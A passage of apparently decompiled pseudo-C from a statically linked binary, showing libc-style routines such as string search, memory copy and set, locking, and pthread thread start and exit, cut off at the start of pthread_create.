  if (__endptr != (char **)0x0) {
    *__endptr = __nptr + (long)(pcStack_110 + (lStack_50 - (long)pcStack_c0));
  }
  if (lStack_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return lVar1;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: strtoumax @ 0010c200
// ---------------------------------------------------------

ulonglong strtoumax(char *__nptr,char **__endptr,int __base)

{
  ulonglong uVar1;
  long in_FS_OFFSET;
  undefined1 auStack_118 [8];
  char *pcStack_110;
  undefined8 uStack_108;
  char *pcStack_c0;
  long lStack_50;
  long lStack_30;
  
  lStack_30 = *(long *)(in_FS_OFFSET + 0x28);
  uStack_108 = DAT_001154b8;
  pcStack_110 = __nptr;
  pcStack_c0 = __nptr;
  __shlim(auStack_118,0);
  uVar1 = __intscan(auStack_118,__base,1,0xffffffffffffffff);
  if (__endptr != (char **)0x0) {
    *__endptr = __nptr + (long)(pcStack_110 + (lStack_50 - (long)pcStack_c0));
  }
  if (lStack_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar1;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: memchr @ 0010c240
// ---------------------------------------------------------

void * memchr(void *__s,int __c,size_t __n)

{
  uint uVar1;
  ulong uVar2;
  
  uVar1 = __c & 0xff;
  uVar2 = (ulong)__s & 7;
  while (uVar2 != 0) {
    if (__n == 0) {
      return (void *)0x0;
    }
                    /* WARNING: Load size is inaccurate */
    if ((byte)*__s == uVar1) goto LAB_0010c277;
    __s = (void *)((long)__s + 1);
    __n = __n - 1;
    uVar2 = (ulong)__s & 7;
  }
  if (__n != 0) {
LAB_0010c277:
                    /* WARNING: Load size is inaccurate */
    if ((byte)*__s == uVar1) goto LAB_0010c300;
    if (__n < 8) goto LAB_0010c300;
    do {
                    /* WARNING: Load size is inaccurate */
      uVar2 = *__s ^ (long)(int)uVar1 * 0x101010101010101;
      if ((~uVar2 & uVar2 + 0xfefefefefefefeff & 0x8080808080808080) != 0) goto LAB_0010c300;
      __n = __n - 8;
      __s = (void *)((long)__s + 8);
    } while (7 < __n);
    for (; __n != 0; __n = __n - 1) {
LAB_0010c300:
                    /* WARNING: Load size is inaccurate */
      if ((byte)*__s == uVar1) {
        return (ulong *)__s;
      }
      __s = (void *)((long)__s + 1);
    }
  }
  return (void *)0x0;
}


// ---------------------------------------------------------
// Function: strchr @ 0010c340
// ---------------------------------------------------------

char * strchr(char *__s,int __c)

{
  char *pcVar1;
  
  pcVar1 = strchrnul(__s,__c);
  if (*pcVar1 != (char)__c) {
    pcVar1 = (char *)0x0;
  }
  return pcVar1;
}


// ---------------------------------------------------------
// Function: strchrnul @ 0010c380
// ---------------------------------------------------------

char * strchrnul(char *__s,int __c)

{
  ulong uVar1;
  byte bVar2;
  size_t sVar3;
  uint uVar4;
  ulong uVar5;
  
  uVar4 = __c & 0xff;
  if (uVar4 == 0) {
    sVar3 = strlen(__s);
    return __s + sVar3;
  }
  while( true ) {
    if (((ulong)__s & 7) == 0) {
      uVar1 = *(ulong *)__s;
      uVar5 = (long)(int)uVar4 * 0x101010101010101 ^ uVar1;
      if (((uVar1 + 0xfefefefefefefeff & ~uVar1 | uVar5 + 0xfefefefefefefeff & ~uVar5) &
          0x8080808080808080) != 0) goto LAB_0010c448;
      do {
        uVar1 = *(ulong *)((long)__s + 8);
        __s = (char *)((long)__s + 8);
        uVar5 = uVar1 ^ (long)(int)uVar4 * 0x101010101010101;
      } while (((uVar1 + 0xfefefefefefefeff & ~uVar1 | ~uVar5 & uVar5 + 0xfefefefefefefeff) &
               0x8080808080808080) == 0);
      bVar2 = (byte)*(ulong *)__s;
      while ((bVar2 != 0 && (bVar2 != uVar4))) {
        __s = (char *)((long)__s + 1);
LAB_0010c448:
        bVar2 = (byte)*(ulong *)__s;
      }
      return (char *)(ulong *)__s;
    }
    if ((byte)*(ulong *)__s == 0) break;
    if ((byte)*(ulong *)__s == uVar4) {
      return (char *)(ulong *)__s;
    }
    __s = (char *)((long)__s + 1);
  }
  return (char *)(ulong *)__s;
}


// ---------------------------------------------------------
// Function: strcmp @ 0010c480
// ---------------------------------------------------------

int strcmp(char *__s1,char *__s2)

{
  long lVar1;
  uint uVar2;
  byte bVar3;
  
  bVar3 = *__s1;
  uVar2 = (uint)(byte)*__s2;
  lVar1 = 0;
  if (bVar3 == *__s2) {
    do {
      if (bVar3 == 0) {
        return -uVar2;
      }
      bVar3 = __s1[lVar1 + 1];
      lVar1 = lVar1 + 1;
      uVar2 = (uint)(byte)__s2[lVar1];
    } while (bVar3 == __s2[lVar1]);
  }
  return bVar3 - uVar2;
}


// ---------------------------------------------------------
// Function: strlen @ 0010c4e0
// ---------------------------------------------------------

size_t strlen(char *__s)

{
  ulong *puVar1;
  ulong *puVar2;
  ulong uVar3;
  
  uVar3 = (ulong)__s & 7;
  puVar2 = (ulong *)__s;
  while( true ) {
    if (uVar3 == 0) {
      uVar3 = ~*puVar2 & *puVar2 + 0xfefefefefefefeff;
      while ((uVar3 & 0x8080808080808080) == 0) {
        puVar1 = puVar2 + 1;
        puVar2 = puVar2 + 1;
        uVar3 = ~*puVar1 & *puVar1 + 0xfefefefefefefeff;
      }
      for (; (char)*puVar2 != '\0'; puVar2 = (ulong *)((long)puVar2 + 1)) {
      }
      return (long)puVar2 - (long)__s;
    }
    if ((char)*puVar2 == '\0') break;
    puVar2 = (ulong *)((long)puVar2 + 1);
    uVar3 = (ulong)puVar2 & 7;
  }
  return (long)puVar2 - (long)__s;
}


// ---------------------------------------------------------
// Function: strncpy @ 0010c570
// ---------------------------------------------------------

char * strncpy(char *__dest,char *__src,size_t __n)

{
  stpncpy(__dest,__src,__n);
  return __dest;
}


// ---------------------------------------------------------
// Function: strnlen @ 0010c580
// ---------------------------------------------------------

size_t strnlen(char *__string,size_t __maxlen)

{
  void *pvVar1;
  size_t sVar2;
  
  pvVar1 = memchr(__string,0,__maxlen);
  sVar2 = (long)pvVar1 - (long)__string;
  if (pvVar1 == (void *)0x0) {
    sVar2 = __maxlen;
  }
  return sVar2;
}


// ---------------------------------------------------------
// Function: twoway_strstr @ 0010c5c0
// ---------------------------------------------------------

void * twoway_strstr(void *param_1,byte *param_2)

{
  byte bVar1;
  byte bVar2;
  void *__s;
  ulong uVar3;
  int iVar4;
  ulong uVar5;
  ulong uVar6;
  ulong uVar7;
  byte bVar8;
  long lVar9;
  ulong uVar10;
  long lVar11;
  void *pvVar12;
  ulong uVar13;
  long in_FS_OFFSET;
  ulong local_888;
  long local_878;
  ulong local_870;
  undefined1 local_868 [16];
  undefined1 local_858 [16];
  ulong auStack_848 [257];
  long local_40;
  
  uVar13 = 0;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  bVar1 = *param_2;
  uVar7 = (ulong)bVar1;
  local_868 = (undefined1  [16])0x0;
  local_858 = (undefined1  [16])0x0;
  uVar5 = uVar7;
  if (bVar1 != 0) {
    do {
      if (*(char *)((long)param_1 + uVar13) == '\0') {
LAB_0010c66f:
        pvVar12 = (void *)0x0;
LAB_0010c672:
        if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
          __stack_chk_fail();
        }
        return pvVar12;
      }
      uVar13 = uVar13 + 1;
      bVar8 = (byte)uVar5;
      auStack_848[uVar5] = uVar13;
      uVar6 = uVar5 >> 6;
      bVar2 = param_2[uVar13];
      uVar5 = (ulong)bVar2;
      *(ulong *)(local_868 + uVar6 * 8) = *(ulong *)(local_868 + uVar6 * 8) | 1L << (bVar8 & 0x3f);
    } while (bVar2 != 0);
    if (uVar13 != 1) {
      lVar11 = 1;
      lVar9 = 1;
      uVar6 = 0;
      uVar10 = 0xffffffffffffffff;
      uVar5 = 1;
      do {
        if (param_2[uVar5] == bVar1) {
          if (lVar9 == lVar11) {
            uVar5 = uVar6 + lVar9;
            uVar6 = uVar10;
            goto LAB_0010c6dc;
          }
          lVar9 = lVar9 + 1;
          uVar3 = uVar6 + lVar9;
          uVar5 = uVar6;
        }
        else {
          if (param_2[uVar5] < bVar1) {
            lVar11 = uVar5 - uVar10;
            uVar6 = uVar10;
          }
          else {
            lVar11 = 1;
            uVar5 = uVar6 + 1;
          }
LAB_0010c6dc:
          lVar9 = 1;
          uVar3 = uVar5 + 1;
          uVar10 = uVar6;
        }
        uVar6 = uVar5;
        uVar5 = uVar3;
        if (uVar13 <= uVar5) goto LAB_0010c709;
        bVar1 = param_2[lVar9 + uVar10];
      } while( true );
    }
  }
  uVar7 = 0;
  lVar11 = 1;
  uVar10 = 0xffffffffffffffff;
LAB_0010c992:
  uVar5 = uVar7;
  local_888 = uVar10;
  local_878 = lVar11;
LAB_0010c799:
  iVar4 = memcmp(param_2,param_2 + local_878,uVar5);
  local_870 = uVar13 - local_878;
  if (iVar4 != 0) {
    local_870 = 0;
    uVar7 = (uVar13 - 1) - local_888;
    if (uVar7 < local_888) {
      uVar7 = local_888;
    }
    local_878 = uVar7 + 1;
  }
  uVar7 = 0;
  pvVar12 = param_1;
LAB_0010c7e0:
  do {
    uVar6 = (long)param_1 - (long)pvVar12;
    __s = param_1;
    while( true ) {
      param_1 = __s;
      if (uVar6 < uVar13) {
        param_1 = memchr(__s,0,uVar13 | 0x3f);
        if (param_1 == (void *)0x0) {
          param_1 = (void *)((long)__s + (uVar13 | 0x3f));
        }
        else if ((ulong)((long)param_1 - (long)pvVar12) < uVar13) goto LAB_0010c66f;
      }
      bVar1 = *(byte *)((long)pvVar12 + (uVar13 - 1));
      if ((*(ulong *)(local_868 + (ulong)(bVar1 >> 6) * 8) >> ((ulong)bVar1 & 0x3f) & 1) == 0) {
        pvVar12 = (void *)((long)pvVar12 + uVar13);
        uVar7 = 0;
        goto LAB_0010c7e0;
      }
      uVar6 = uVar13 - auStack_848[bVar1];
      if (uVar6 == 0) break;
      if (uVar6 <= uVar7) {
        uVar6 = uVar7;
      }
      uVar7 = 0;
      pvVar12 = (void *)((long)pvVar12 + uVar6);
      uVar6 = (long)param_1 - (long)pvVar12;
      __s = param_1;
    }
    uVar6 = uVar5;
    if (uVar5 <= uVar7) {
      uVar6 = uVar7;
    }
    bVar1 = param_2[uVar6];
    while (uVar10 = uVar5, bVar1 != 0) {
      if (*(byte *)((long)pvVar12 + uVar6) != bVar1) {
        uVar7 = 0;
        pvVar12 = (void *)((long)pvVar12 + (uVar6 - local_888));
        goto LAB_0010c7e0;
      }
      uVar6 = uVar6 + 1;
      bVar1 = param_2[uVar6];
    }
    do {
      if (uVar10 <= uVar7) goto LAB_0010c672;
      uVar10 = uVar10 - 1;
    } while (param_2[uVar10] == *(byte *)((long)pvVar12 + uVar10));
    pvVar12 = (void *)((long)pvVar12 + local_878);
    uVar7 = local_870;
  } while( true );
LAB_0010c709:
  local_878 = 1;
  lVar9 = 1;
  uVar6 = 0;
  uVar5 = 1;
  local_888 = 0xffffffffffffffff;
  do {
    if (param_2[uVar5] == (byte)uVar7) {
      if (lVar9 == local_878) {
        uVar5 = uVar6 + lVar9;
        goto LAB_0010c74d;
      }
      lVar9 = lVar9 + 1;
      uVar7 = lVar9 + uVar6;
    }
    else {
      if ((byte)uVar7 < param_2[uVar5]) {
        local_878 = uVar5 - local_888;
      }
      else {
        uVar5 = uVar6 + 1;
        local_878 = 1;
        local_888 = uVar6;
      }
LAB_0010c74d:
      lVar9 = 1;
      uVar7 = uVar5 + 1;
      uVar6 = uVar5;
    }
    uVar5 = uVar7;
    if (uVar13 <= uVar5) break;
    uVar7 = (ulong)param_2[local_888 + lVar9];
  } while( true );
  uVar5 = local_888 + 1;
  uVar7 = uVar10 + 1;
  if (uVar7 < uVar5) goto LAB_0010c799;
  goto LAB_0010c992;
}


// ---------------------------------------------------------
// Function: strstr @ 0010c9c0
// ---------------------------------------------------------

char * strstr(char *__haystack,char *__needle)

{
  byte *pbVar1;
  uint *puVar2;
  char *pcVar3;
  byte *pbVar4;
  ushort *puVar5;
  uint uVar6;
  uint uVar7;
  
  if (*__needle == '\0') {
    return __haystack;
  }
  puVar2 = (uint *)strchr(__haystack,(int)*__needle);
  if ((puVar2 != (uint *)0x0) && (__needle[1] != 0)) {
    if (*(byte *)((long)puVar2 + 1) != 0) {
      if (__needle[2] == 0) {
        uVar7 = (uint)(ushort)((ushort)*puVar2 << 8 | (ushort)*puVar2 >> 8);
        do {
          if ((ushort)(*(ushort *)__needle << 8 | *(ushort *)__needle >> 8) == (ushort)uVar7) {
            return (char *)puVar2;
          }
          puVar5 = (ushort *)((long)puVar2 + 2);
          uVar7 = uVar7 << 8 | (uint)*(byte *)puVar5;
          puVar2 = (uint *)((long)puVar2 + 1);
        } while (*(byte *)puVar5 != 0);
      }
      else if (*(byte *)((long)puVar2 + 2) != 0) {
        if (__needle[3] == '\0') {
          puVar5 = (ushort *)((long)puVar2 + 2);
          uVar7 = (uint)*(byte *)((long)puVar2 + 1) << 0x10 | (uint)*(byte *)((long)puVar2 + 2) << 8
                  | (uint)(byte)*puVar2 << 0x18;
          do {
            if (uVar7 == ((uint)(byte)__needle[1] << 0x10 | (uint)(byte)__needle[2] << 8 |
                         (uint)(byte)*__needle << 0x18)) {
              return (char *)(puVar5 + -1);
            }
            pbVar4 = (byte *)((long)puVar5 + 1);
            puVar5 = (ushort *)((long)puVar5 + 1);
            uVar7 = (uVar7 | *pbVar4) << 8;
          } while (*pbVar4 != 0);
        }
        else if (*(byte *)((long)puVar2 + 3) != 0) {
          if (__needle[4] != '\0') {
            pcVar3 = (char *)twoway_strstr(puVar2,__needle);
            return pcVar3;
          }
          uVar7 = *(uint *)__needle;
          uVar6 = *puVar2;
          pbVar4 = (byte *)((long)puVar2 + 3);
          uVar6 = uVar6 >> 0x18 | (uVar6 & 0xff0000) >> 8 | (uVar6 & 0xff00) << 8 | uVar6 << 0x18;
          do {
            if (uVar6 == (uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8 |
                         uVar7 << 0x18)) {
              return (char *)(pbVar4 + -3);
            }
            pbVar1 = pbVar4 + 1;
            pbVar4 = pbVar4 + 1;
            uVar6 = uVar6 << 8 | (uint)*pbVar1;
          } while (*pbVar1 != 0);
        }
      }
    }
    puVar2 = (uint *)0x0;
  }
  return (char *)puVar2;
}


// ---------------------------------------------------------
// Function: memcpy @ 0010cb23
// ---------------------------------------------------------

void * memcpy(void *__dest,void *__src,size_t __n)

{
  void *pvVar1;
  ulong uVar2;
  uint uVar3;
  
  pvVar1 = __dest;
  if (7 < __n) {
    uVar2 = (ulong)__dest & 7;
    while (uVar2 != 0) {
                    /* WARNING: Load size is inaccurate */
      *(undefined1 *)__dest = *__src;
      __n = __n - 1;
      uVar2 = (ulong)((long)__dest + 1) & 7;
      __dest = (undefined8 *)((long)__dest + 1);
      __src = (undefined8 *)((long)__src + 1);
    }
  }
                    /* WARNING: Load size is inaccurate */
  for (uVar2 = __n >> 3; uVar2 != 0; uVar2 = uVar2 - 1) {
    *(undefined8 *)__dest = *__src;
    __src = (undefined8 *)((long)__src + 8);
    __dest = (undefined8 *)((long)__dest + 8);
  }
  uVar3 = (uint)__n & 7;
  if ((__n & 7) != 0) {
    do {
                    /* WARNING: Load size is inaccurate */
      *(undefined1 *)__dest = *__src;
      uVar3 = uVar3 - 1;
      __src = (undefined8 *)((long)__src + 1);
      __dest = (undefined8 *)((long)__dest + 1);
    } while (uVar3 != 0);
  }
  return pvVar1;
}


// ---------------------------------------------------------
// Function: memmove @ 0010cb55
// ---------------------------------------------------------

void * memmove(void *__dest,void *__src,size_t __n)

{
  void *pvVar1;
  ulong uVar2;
  uint uVar3;
  undefined1 *puVar4;
  undefined1 *puVar5;
  
  if (__n <= (ulong)((long)__dest - (long)__src)) {
    pvVar1 = __dest;
    if (7 < __n) {
      uVar2 = (ulong)__dest & 7;
      while (uVar2 != 0) {
                    /* WARNING: Load size is inaccurate */
        *(undefined1 *)__dest = *__src;
        __n = __n - 1;
        uVar2 = (ulong)((long)__dest + 1) & 7;
        __dest = (undefined8 *)((long)__dest + 1);
        __src = (undefined8 *)((long)__src + 1);
      }
    }
                    /* WARNING: Load size is inaccurate */
    for (uVar2 = __n >> 3; uVar2 != 0; uVar2 = uVar2 - 1) {
      *(undefined8 *)__dest = *__src;
      __src = (undefined8 *)((long)__src + 8);
      __dest = (undefined8 *)((long)__dest + 8);
    }
    uVar3 = (uint)__n & 7;
    if ((__n & 7) != 0) {
      do {
                    /* WARNING: Load size is inaccurate */
        *(undefined1 *)__dest = *__src;
        uVar3 = uVar3 - 1;
        __src = (undefined8 *)((long)__src + 1);
        __dest = (undefined8 *)((long)__dest + 1);
      } while (uVar3 != 0);
    }
    return pvVar1;
  }
  puVar4 = (undefined1 *)((long)__src + (__n - 1));
  puVar5 = (undefined1 *)((long)__dest + (__n - 1));
  for (; __n != 0; __n = __n - 1) {
    *puVar5 = *puVar4;
    puVar4 = puVar4 + -1;
    puVar5 = puVar5 + -1;
  }
  return puVar5 + 1;
}


// ---------------------------------------------------------
// Function: memset @ 0010cb7a
// ---------------------------------------------------------

void * memset(void *__s,int __c,size_t __n)

{
  long lVar1;
  ulong uVar2;
  uint uVar3;
  byte bVar4;
  long *plVar5;
  
  bVar4 = (byte)__c;
  lVar1 = (ulong)bVar4 * 0x101010101010101;
  uVar3 = (uint)__n;
  if (__n < 0x7f) {
    if (uVar3 != 0) {
      *(byte *)__s = bVar4;
      *(byte *)((long)__s + (__n - 1)) = bVar4;
      if (2 < uVar3) {
        *(short *)((long)__s + 1) = (short)lVar1;
        *(short *)((long)__s + (__n - 3)) = (short)lVar1;
        if (6 < uVar3) {
          *(int *)((long)__s + 3) = (int)lVar1;
          *(int *)((long)__s + (__n - 7)) = (int)lVar1;
          if (0xe < uVar3) {
            *(long *)((long)__s + 7) = lVar1;
            *(long *)((long)__s + (__n - 0xf)) = lVar1;
            if (0x1e < uVar3) {
              *(long *)((long)__s + 0xf) = lVar1;
              *(long *)((long)__s + 0x17) = lVar1;
              *(long *)((long)__s + (__n - 0x1f)) = lVar1;
              *(long *)((long)__s + (__n - 0x17)) = lVar1;
              if (0x3e < uVar3) {
                *(long *)((long)__s + 0x1f) = lVar1;
                *(long *)((long)__s + 0x27) = lVar1;
                *(long *)((long)__s + 0x2f) = lVar1;
                *(long *)((long)__s + 0x37) = lVar1;
                *(long *)((long)__s + (__n - 0x3f)) = lVar1;
                *(long *)((long)__s + (__n - 0x37)) = lVar1;
                *(long *)((long)__s + (__n - 0x2f)) = lVar1;
                *(long *)((long)__s + (__n - 0x27)) = lVar1;
              }
            }
          }
        }
      }
    }
    return __s;
  }
  *(long *)((long)__s + (__n - 8)) = lVar1;
  plVar5 = (long *)__s;
  if (((ulong)__s & 0xf) != 0) {
    uVar2 = (ulong)(-(int)__s & 0xf);
    *(long *)__s = lVar1;
    *(long *)((long)__s + 8) = lVar1;
    __n = __n - uVar2;
    plVar5 = (long *)((long)__s + uVar2);
  }
  for (uVar2 = __n >> 3; uVar2 != 0; uVar2 = uVar2 - 1) {
    *plVar5 = lVar1;
    plVar5 = plVar5 + 1;
  }
  return __s;
}


// ---------------------------------------------------------
// Function: __lock @ 0010cc40
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0010cd05) */

void __lock(int *param_1)

{
  char cVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  
  cVar1 = DAT_00118503;
  if (DAT_00118503 != '\0') {
    LOCK();
    iVar5 = *param_1;
    if (iVar5 == 0) {
      *param_1 = -0x7fffffff;
      iVar5 = 0;
    }
    UNLOCK();
    if (cVar1 < '\0') {
      DAT_00118503 = '\0';
      if (iVar5 == 0) {
        return;
      }
    }
    else if (iVar5 == 0) {
      return;
    }
    iVar4 = 10;
    do {
      if (iVar5 < 0) {
        iVar3 = iVar5;
        iVar5 = iVar5 + 0x7fffffff;
      }
      else {
        iVar3 = iVar5 + -0x7fffffff;
      }
      LOCK();
      iVar2 = *param_1;
      if (iVar5 == iVar2) {
        *param_1 = iVar3;
        iVar2 = iVar5;
      }
      UNLOCK();
      if (iVar5 == iVar2) {
        return;
      }
      iVar4 = iVar4 + -1;
      iVar5 = iVar2;
    } while (iVar4 != 0);
    LOCK();
    iVar5 = *param_1;
    *param_1 = *param_1 + 1;
    UNLOCK();
    iVar5 = iVar5 + 1;
    do {
      iVar4 = iVar5;
      if (iVar5 < 0) {
        syscall();
        iVar4 = iVar5 + 0x7fffffff;
      }
      LOCK();
      iVar5 = *param_1;
      if (iVar4 == iVar5) {
        *param_1 = iVar4 + -0x80000000;
        iVar5 = iVar4;
      }
      UNLOCK();
    } while (iVar4 != iVar5);
  }
  return;
}


// ---------------------------------------------------------
// Function: __unlock @ 0010cd20
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0010cd57) */

undefined1  [16] __unlock(uint *param_1,undefined8 param_2,undefined8 param_3)

{
  uint uVar1;
  ulong uVar2;
  undefined1 auVar3 [16];
  
  uVar2 = (ulong)*param_1;
  if ((int)*param_1 < 0) {
    LOCK();
    uVar1 = *param_1;
    uVar2 = (ulong)uVar1;
    *param_1 = *param_1 + 0x7fffffff;
    UNLOCK();
    if (uVar1 != 0x80000001) {
      uVar2 = 0xca;
      param_3 = 1;
      syscall();
    }
  }
  auVar3._8_8_ = param_3;
  auVar3._0_8_ = uVar2;
  return auVar3;
}


// ---------------------------------------------------------
// Function: sccp @ 0010cd70
// ---------------------------------------------------------

undefined1  [16] sccp(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  undefined1 auVar1 [16];
  
  syscall();
  auVar1._8_8_ = param_4;
  auVar1._0_8_ = param_1;
  return auVar1;
}


// ---------------------------------------------------------
// Function: __syscall_cp @ 0010cd90
// ---------------------------------------------------------

undefined1  [16]
__syscall_cp(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  undefined1 auVar1 [16];
  
  syscall();
  auVar1._8_8_ = param_4;
  auVar1._0_8_ = param_1;
  return auVar1;
}


// ---------------------------------------------------------
// Function: dummy_0 @ 0010cda0
// ---------------------------------------------------------

void dummy_0(void)

{
  return;
}


// ---------------------------------------------------------
// Function: __tl_lock @ 0010cdb0
// ---------------------------------------------------------

void __tl_lock(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  long *in_FS_OFFSET;
  
  iVar1 = *(int *)(*in_FS_OFFSET + 0x30);
  if (iVar1 != __thread_list_lock) {
    while( true ) {
      iVar3 = 0;
      LOCK();
      iVar2 = iVar1;
      if (__thread_list_lock != 0) {
        iVar3 = __thread_list_lock;
        iVar2 = __thread_list_lock;
      }
      __thread_list_lock = iVar2;
      UNLOCK();
      if (iVar3 == 0) break;
      __wait(&__thread_list_lock,&tl_lock_waiters,iVar3,0);
    }
    return;
  }
  tl_lock_count = tl_lock_count + 1;
  return;
}


// ---------------------------------------------------------
// Function: __tl_unlock @ 0010ce10
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0010ce60) */

undefined1  [16] __tl_unlock(undefined8 param_1,undefined8 param_2,undefined8 param_3)

{
  ulong uVar1;
  undefined1 auVar2 [16];
  undefined1 auVar3 [16];
  
  if (tl_lock_count == 0) {
    __thread_list_lock = tl_lock_count;
    LOCK();
    UNLOCK();
    uVar1 = (ulong)tl_lock_waiters;
    if (tl_lock_waiters != 0) {
      uVar1 = 0xca;
      param_3 = 1;
      syscall();
    }
    auVar2._8_8_ = param_3;
    auVar2._0_8_ = uVar1;
    return auVar2;
  }
  auVar3._0_4_ = tl_lock_count - 1;
  auVar3._4_4_ = 0;
  tl_lock_count = auVar3._0_4_;
  auVar3._8_8_ = param_3;
  return auVar3;
}


// ---------------------------------------------------------
// Function: __tl_sync @ 0010ce70
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0010cec8) */

ulong __tl_sync(void)

{
  ulong in_RAX;
  ulong uVar1;
  
  if (__thread_list_lock != 0) {
    __wait(&__thread_list_lock,&tl_lock_waiters,__thread_list_lock,0);
    uVar1 = (ulong)tl_lock_waiters;
    if (tl_lock_waiters != 0) {
      uVar1 = 0xca;
      syscall();
    }
    return uVar1;
  }
  return in_RAX;
}


// ---------------------------------------------------------
// Function: pthread_exit @ 0010cee0
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0010d0f5) */
/* WARNING: Removing unreachable block (ram,0x0010d079) */

void pthread_exit(void *__retval)

{
  int iVar1;
  int iVar2;
  long lVar3;
  undefined8 *puVar4;
  code *pcVar5;
  undefined8 uVar6;
  long lVar7;
  int iVar8;
  long *in_FS_OFFSET;
  undefined1 local_b8 [136];
  long local_30;
  
  lVar3 = *in_FS_OFFSET;
  local_30 = in_FS_OFFSET[5];
  puVar4 = *(undefined8 **)(lVar3 + 0x78);
  *(undefined1 *)(lVar3 + 0x40) = 1;
  *(void **)(lVar3 + 0x70) = __retval;
  *(undefined1 *)(lVar3 + 0x41) = 0;
  while (puVar4 != (undefined8 *)0x0) {
    pcVar5 = (code *)*puVar4;
    uVar6 = puVar4[1];
    *(undefined8 *)(lVar3 + 0x78) = puVar4[2];
    (*pcVar5)(uVar6);
    puVar4 = *(undefined8 **)(lVar3 + 0x78);
  }
  dummy_0();
  __block_app_sigs(local_b8);
  LOCK();
  iVar8 = *(int *)(lVar3 + 0x38);
  if (iVar8 == 2) {
    *(int *)(lVar3 + 0x38) = 1;
    iVar8 = 2;
  }
  UNLOCK();
  if ((iVar8 == 3) && (*(long *)(lVar3 + 0x48) != 0)) {
    __vm_wait();
  }
  __lock(lVar3 + 0xb0);
  __tl_lock();
  if (*(long *)(lVar3 + 0x18) == lVar3) {
    __tl_unlock();
    __unlock(lVar3 + 0xb0);
    *(int *)(lVar3 + 0x38) = iVar8;
    __restore_sigs();
                    /* WARNING: Subroutine does not return */
    exit(0);
  }
  *(undefined4 *)(lVar3 + 0x30) = 0;
  __unlock(lVar3 + 0xb0);
  __vm_lock();
  while ((puVar4 = *(undefined8 **)(lVar3 + 0x88), puVar4 != (undefined8 *)0x0 &&
         (puVar4 != (undefined8 *)(lVar3 + 0x88)))) {
    iVar2 = *(int *)(puVar4 + -3);
    *(undefined8 **)(lVar3 + 0x98) = puVar4;
    *(undefined8 *)(lVar3 + 0x88) = *puVar4;
    LOCK();
    iVar1 = *(int *)((long)puVar4 + -0x1c);
    *(int *)((long)puVar4 + -0x1c) = 0x40000000;
    UNLOCK();
    *(undefined8 *)(lVar3 + 0x98) = 0;
    if ((iVar1 < 0) || (iVar2 != 0)) {
      syscall();
    }
  }
  __vm_unlock();
  dummy_0();
  dummy_0();
  DAT_00118504 = DAT_00118504 + -1;
  if (DAT_00118504 == 0) {
    DAT_00118503 = 0xff;
  }
  lVar7 = *(long *)(lVar3 + 0x10);
  *(long *)(*(long *)(lVar3 + 0x18) + 0x10) = lVar7;
  *(undefined8 *)(lVar7 + 0x18) = *(undefined8 *)(lVar3 + 0x18);
  *(long *)(lVar3 + 0x10) = lVar3;
  *(long *)(lVar3 + 0x18) = lVar3;
  if ((iVar8 == 3) && (*(long *)(lVar3 + 0x48) != 0)) {
    __block_all_sigs(local_b8);
    if (*(long *)(lVar3 + 0x90) != 0) {
      syscall();
    }
    __unmapself(*(undefined8 *)(lVar3 + 0x48),*(undefined8 *)(lVar3 + 0x50));
  }
  *(undefined4 *)(lVar3 + 0x38) = 0;
  LOCK();
  UNLOCK();
  syscall();
  do {
    syscall();
  } while( true );
}


// ---------------------------------------------------------
// Function: start @ 0010d130
// ---------------------------------------------------------

void start(undefined8 *param_1)

{
  int iVar1;
  void *__retval;
  undefined8 in_R9;
  
  if (*(int *)(param_1 + 2) != 0) {
    LOCK();
    iVar1 = *(int *)(param_1 + 2);
    if (iVar1 == 1) {
      *(int *)(param_1 + 2) = 2;
      iVar1 = 1;
    }
    UNLOCK();
    if (iVar1 == 1) {
      __wait(param_1 + 2,0,2,1,param_1,in_R9,param_1 + 2);
    }
    if (*(int *)(param_1 + 2) != 0) {
      syscall();
      do {
        syscall();
      } while( true );
    }
  }
  syscall();
  __retval = (void *)(*(code *)*param_1)(param_1[1],param_1 + 3,0);
                    /* WARNING: Subroutine does not return */
  pthread_exit(__retval);
}


// ---------------------------------------------------------
// Function: start_c11 @ 0010d1d0
// ---------------------------------------------------------

void start_c11(undefined8 *param_1)

{
  int iVar1;
  
  iVar1 = (*(code *)*param_1)(param_1[1]);
                    /* WARNING: Subroutine does not return */
  pthread_exit((void *)(long)iVar1);
}


// ---------------------------------------------------------
// Function: __do_cleanup_push @ 0010d1f0
// ---------------------------------------------------------

void __do_cleanup_push(long param_1)

{
  long lVar1;
  long *in_FS_OFFSET;
  
  lVar1 = *in_FS_OFFSET;
  *(undefined8 *)(param_1 + 0x10) = *(undefined8 *)(lVar1 + 0x78);
  *(long *)(lVar1 + 0x78) = param_1;
  return;
}


// ---------------------------------------------------------
// Function: __do_cleanup_pop @ 0010d210
// ---------------------------------------------------------

void __do_cleanup_pop(long param_1)

{
  long *in_FS_OFFSET;
  
  *(undefined8 *)(*in_FS_OFFSET + 0x78) = *(undefined8 *)(param_1 + 0x10);
  return;
}


// ---------------------------------------------------------
// Function: pthread_create @ 0010d240
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0010d81f) */
/* WARNING: Removing unreachable block (ram,0x0010d92f) */
/* WARNING: Removing unreachable block (ram,0x0010d7f7) */
/* WARNING: Removing unreachable block (ram,0x0010d804) */
/* WARNING: Removing unreachable block (ram,0x0010d860) */

int pthread_create(pthread_t *__newthread,pthread_attr_t *__attr,__start_routine *__start_routine,
                  void *__arg)

{
  long lVar1;
  int iVar2;
  int iVar3;
  void *__addr;
